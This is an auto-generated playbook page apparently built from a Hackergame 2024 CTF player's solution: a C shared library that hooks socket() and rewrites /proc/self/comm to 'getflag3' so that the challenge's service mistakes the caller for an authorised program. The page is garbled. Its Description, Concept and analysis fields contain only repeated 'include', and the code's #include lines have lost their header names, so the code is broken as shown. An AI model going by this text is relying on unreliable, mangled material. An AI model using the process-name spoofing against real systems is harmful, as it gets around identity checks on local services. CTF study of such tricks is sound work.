# set comm to getflag3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ED93E1C21C35278F`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/GalaxySnail/src/q20_不太分布式的软总线/set_comm_to_getflag3.c
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/GalaxySnail/src/q20_不太分布式的软总线/set_comm_to_getflag3.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

include  include  include  include  include  include

## Concept

include  include  include  include  include  include

## Objective

Use the documented set comm to getflag3 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- set comm to getflag3
- miscellaneous

## Phases

### analysis: Review the documented script

include  include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: set comm to getflag3

Run the documented set comm to getflag3 script with challenge-specific values.

```c
// zig build-lib -dynamic -target x86_64-linux-gnu -OReleaseSmall -fstrip -lc set_comm_to_getflag3.c
#include 
#include 
#include 
#include 
#include 
#include 

static void set_comm(const char *comm)
{
    int fd = open("/proc/self/comm", O_RDWR);
    if (fd < 0) {
        perror("open /proc/self/comm failed: ");
        exit(1);
    }
    ssize_t ret = write(fd, comm, strlen(comm));
    if (ret < 0) {
        perror("write failed: ");
        exit(1);
    } else if (ret < strlen(comm)) {
        fprintf(stderr, "write too few bytes: %zd\n", ret);
        exit(1);
    }
    close(fd);
}

int socket(int domain, int type, int protocol)
{
    set_comm("getflag3");
    return syscall(SYS_socket, domain, type, protocol);
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/GalaxySnail/src/q20_不太分布式的软总线/set_comm_to_getflag3.c`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/GalaxySnail/src/q20_不太分布式的软总线/set_comm_to_getflag3.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
